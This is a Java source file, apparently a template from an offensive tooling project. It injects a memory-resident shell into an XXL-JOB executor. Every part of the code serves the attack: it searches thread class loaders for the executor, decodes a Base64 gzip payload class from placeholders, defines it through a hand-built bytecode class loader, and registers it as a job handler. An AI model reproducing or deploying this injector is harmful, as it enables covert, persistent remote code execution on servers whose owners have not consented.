package com.noone.javagen.injector;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.DataOutputStream;
import java.io.IOException;
import java.lang.reflect.Constructor;
import java.lang.reflect.InvocationTargetException;
import java.lang.reflect.Method;
import java.lang.invoke.MethodHandles;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.Base64;
import java.util.List;
import java.util.Set;
import java.util.zip.GZIPInputStream;

public class XxlJobHandlerInjector {

    private static String msg = "";
    private static boolean ok = false;

    public String getClassName() {
        return "{{className}}";
    }

    public String getBase64String() throws IOException {
        return "{{base64Str}}";
    }

    public String getUrlPattern() {
        return "{{urlPattern}}";
    }

    public XxlJobHandlerInjector() {
        if (ok) {
            return;
        }
        try {
            msg = inject() ? "[*] xxl-job handler ready" : "[-] XxlJobExecutor not found";
        } catch (Throwable t) {
            msg = "[-] xxl-job inject failed: " + t.getClass().getName() + ": " + t.getMessage();
        }
        ok = true;
    }

    public String toString() {
        return msg;
    }

    public boolean inject() throws Exception {
        ClassLoader cl = findXxlJobClassLoader();
        if (cl == null) {
            return false;
        }
        Class<?> executorCls = Class.forName("com.xxl.job.core.executor.XxlJobExecutor", false, cl);
        Class<?> iJobHandlerCls = Class.forName("com.xxl.job.core.handler.IJobHandler", false, cl);
        Class<?> methodJobHandlerCls = Class.forName("com.xxl.job.core.handler.impl.MethodJobHandler", false, cl);

        Object shell = loadShell(cl);
        Method shellMethod;
        boolean zeroArg = hasZeroArgExecute(iJobHandlerCls);
        if (zeroArg) {
            shellMethod = shell.getClass().getMethod("execute", new Class[0]);
        } else {
            shellMethod = shell.getClass().getMethod("execute", new Class[]{String.class});
        }

        Constructor<?> ctor = methodJobHandlerCls.getConstructor(
                new Class[]{Object.class, Method.class, Method.class, Method.class});
        Object methodJobHandler = ctor.newInstance(new Object[]{shell, shellMethod, null, null});

        String handlerName = sanitizeHandlerName(getUrlPattern());
        Method regist = executorCls.getMethod("registJobHandler", new Class[]{String.class, iJobHandlerCls});
        regist.invoke(null, new Object[]{handlerName, methodJobHandler});
        return true;
    }

    private static boolean hasZeroArgExecute(Class<?> iJobHandlerCls) {
        try {
            iJobHandlerCls.getDeclaredMethod("execute", new Class[0]);
            return true;
        } catch (NoSuchMethodException ignored) {
            return false;
        }
    }

    private static String sanitizeHandlerName(String raw) {
        if (raw == null || raw.length() == 0 || "/*".equals(raw) || "{{urlPattern}}".equals(raw)) {
            return "nooneJobHandler";
        }
        String s = raw.startsWith("/") ? raw.substring(1) : raw;
        return s.length() == 0 ? "nooneJobHandler" : s;
    }

    private ClassLoader findXxlJobClassLoader() {
        ClassLoader ctx = Thread.currentThread().getContextClassLoader();
        if (hasXxlJob(ctx)) return ctx;
        Set<Thread> threads = Thread.getAllStackTraces().keySet();
        for (Thread t : threads) {
            if (t == null) continue;
            if (hasXxlJob(t.getContextClassLoader())) return t.getContextClassLoader();
            if (hasXxlJob(t.getClass().getClassLoader())) return t.getClass().getClassLoader();
        }
        if (hasXxlJob(getClass().getClassLoader())) return getClass().getClassLoader();
        return null;
    }

    private static boolean hasXxlJob(ClassLoader cl) {
        if (cl == null) return false;
        try {
            Class.forName("com.xxl.job.core.executor.XxlJobExecutor", false, cl);
            return true;
        } catch (Throwable ignored) {
            return false;
        }
    }

    private Object loadShell(ClassLoader cl) throws Exception {
        Class<?> clazz;
        try {
            clazz = cl.loadClass(getClassName());
        } catch (Throwable ignored) {
            byte[] raw = gzipDecompress(Base64.getDecoder().decode(getBase64String()));
            clazz = defineInChildLoader(cl, getClassName(), raw);
        }
        return clazz.newInstance();
    }

    private static int loaderSequence;

    private static synchronized Class<?> defineInChildLoader(ClassLoader target, String name, byte[] bytes) throws Exception {
        String ownerName = XxlJobHandlerInjector.class.getName();
        String helperName = ownerName + "$__Loader" + (++loaderSequence);
        byte[] helperBytes = buildDefineClassHelper(helperName.replace('.', '/'));
        Class<?> helperClass = defineHelperClass(helperName, helperBytes);
        Object loader = helperClass.getConstructor(new Class[]{ClassLoader.class}).newInstance(new Object[]{target});
        return (Class<?>) helperClass.getMethod("d", new Class[]{String.class, byte[].class})
                .invoke(loader, new Object[]{name, bytes});
    }

    private static Class<?> defineHelperClass(String name, byte[] bytes) throws Exception {
        ClassLoader ownerLoader = XxlJobHandlerInjector.class.getClassLoader();
        try {
            Class<?> lookupType = Class.forName("java.lang.invoke.MethodHandles$Lookup");
            Method define = lookupType.getMethod("defineClass", new Class[]{byte[].class});
            return (Class<?>) define.invoke(MethodHandles.lookup(), new Object[]{bytes});
        } catch (ClassNotFoundException ignored) {
            return defineOnJava8(ownerLoader, name, bytes);
        } catch (NoSuchMethodException ignored) {
            return defineOnJava8(ownerLoader, name, bytes);
        } catch (InvocationTargetException error) {
            Throwable cause = error.getTargetException();
            if (cause instanceof LinkageError) {
                return Class.forName(name, false, ownerLoader);
            }
            throw asException(cause);
        }
    }

    private static Class<?> defineOnJava8(ClassLoader ownerLoader, String name, byte[] bytes) throws Exception {
        String spec = System.getProperty("java.specification.version", "");
        if (!"1.8".equals(spec)) {
            throw new IllegalStateException("MethodHandles.Lookup#defineClass is unavailable on Java " + spec);
        }
        Method defineClass = ClassLoader.class.getDeclaredMethod(
                "defineClass", new Class[]{String.class, byte[].class, Integer.TYPE, Integer.TYPE});
        defineClass.setAccessible(true);
        return (Class<?>) defineClass.invoke(ownerLoader, new Object[]{name, bytes, Integer.valueOf(0), Integer.valueOf(bytes.length)});
    }

    private static Exception asException(Throwable error) {
        return error instanceof Exception ? (Exception) error : new RuntimeException(error);
    }

    private static byte[] buildDefineClassHelper(String internalName) throws IOException {
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        DataOutputStream dos = new DataOutputStream(baos);
        dos.writeInt(0xCAFEBABE);
        dos.writeShort(0);
        dos.writeShort(52);

        List<byte[]> cp = new ArrayList<byte[]>();
        cp.add(null);
        int cThis = addClass(cp, internalName);
        int cSuper = addClass(cp, "java/lang/ClassLoader");
        int uInit = addUtf8(cp, "<init>");
        int uInitDesc = addUtf8(cp, "(Ljava/lang/ClassLoader;)V");
        int nSuperInit = addNameAndType(cp, uInit, uInitDesc);
        int mSuperInit = addMethodref(cp, cSuper, nSuperInit);
        int uDefine = addUtf8(cp, "d");
        int uDefineDesc = addUtf8(cp, "(Ljava/lang/String;[B)Ljava/lang/Class;");
        int uParentDefine = addUtf8(cp, "defineClass");
        int uParentDefineDesc = addUtf8(cp, "(Ljava/lang/String;[BII)Ljava/lang/Class;");
        int nParentDefine = addNameAndType(cp, uParentDefine, uParentDefineDesc);
        int mParentDefine = addMethodref(cp, cSuper, nParentDefine);
        int uCode = addUtf8(cp, "Code");

        dos.writeShort(cp.size());
        for (int i = 1; i < cp.size(); i++) {
            dos.write(cp.get(i));
        }
        dos.writeShort(0x0021);
        dos.writeShort(cThis);
        dos.writeShort(cSuper);
        dos.writeShort(0);
        dos.writeShort(0);
        dos.writeShort(2);
        writeSimpleMethod(dos, uInit, uInitDesc, uCode, 2, 2, new byte[]{
                0x2a,
                0x2b,
                (byte) 0xb7, (byte) (mSuperInit >> 8), (byte) mSuperInit,
                (byte) 0xb1
        });
        writeSimpleMethod(dos, uDefine, uDefineDesc, uCode, 5, 3, new byte[]{
                0x2a,
                0x2b,
                0x2c,
                0x03,
                0x2c,
                (byte) 0xbe,
                (byte) 0xb7, (byte) (mParentDefine >> 8), (byte) mParentDefine,
                (byte) 0xb0
        });
        dos.writeShort(0);
        dos.flush();
        return baos.toByteArray();
    }

    private static void writeSimpleMethod(DataOutputStream dos, int nameIdx, int descIdx, int codeIdx,
                                          int maxStack, int maxLocals, byte[] code) throws IOException {
        dos.writeShort(0x0001);
        dos.writeShort(nameIdx);
        dos.writeShort(descIdx);
        dos.writeShort(1);
        dos.writeShort(codeIdx);
        dos.writeInt(12 + code.length);
        dos.writeShort(maxStack);
        dos.writeShort(maxLocals);
        dos.writeInt(code.length);
        dos.write(code);
        dos.writeShort(0);
        dos.writeShort(0);
    }

    private static int addUtf8(List<byte[]> cp, String s) throws IOException {
        ByteArrayOutputStream b = new ByteArrayOutputStream();
        DataOutputStream d = new DataOutputStream(b);
        d.writeByte(1);
        byte[] utf = s.getBytes(StandardCharsets.UTF_8);
        d.writeShort(utf.length);
        d.write(utf);
        cp.add(b.toByteArray());
        return cp.size() - 1;
    }

    private static int addClass(List<byte[]> cp, String name) throws IOException {
        int u = addUtf8(cp, name);
        cp.add(new byte[]{7, (byte) (u >> 8), (byte) u});
        return cp.size() - 1;
    }

    private static int addNameAndType(List<byte[]> cp, int nameIdx, int descIdx) {
        cp.add(new byte[]{12, (byte) (nameIdx >> 8), (byte) nameIdx, (byte) (descIdx >> 8), (byte) descIdx});
        return cp.size() - 1;
    }

    private static int addMethodref(List<byte[]> cp, int clsIdx, int ntIdx) {
        cp.add(new byte[]{10, (byte) (clsIdx >> 8), (byte) clsIdx, (byte) (ntIdx >> 8), (byte) ntIdx});
        return cp.size() - 1;
    }

    private static byte[] gzipDecompress(byte[] data) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        GZIPInputStream gzip = new GZIPInputStream(new ByteArrayInputStream(data));
        try {
            byte[] buf = new byte[4096];
            int n;
            while ((n = gzip.read(buf)) >= 0) {
                out.write(buf, 0, n);
            }
        } finally {
            gzip.close();
        }
        return out.toByteArray();
    }
}
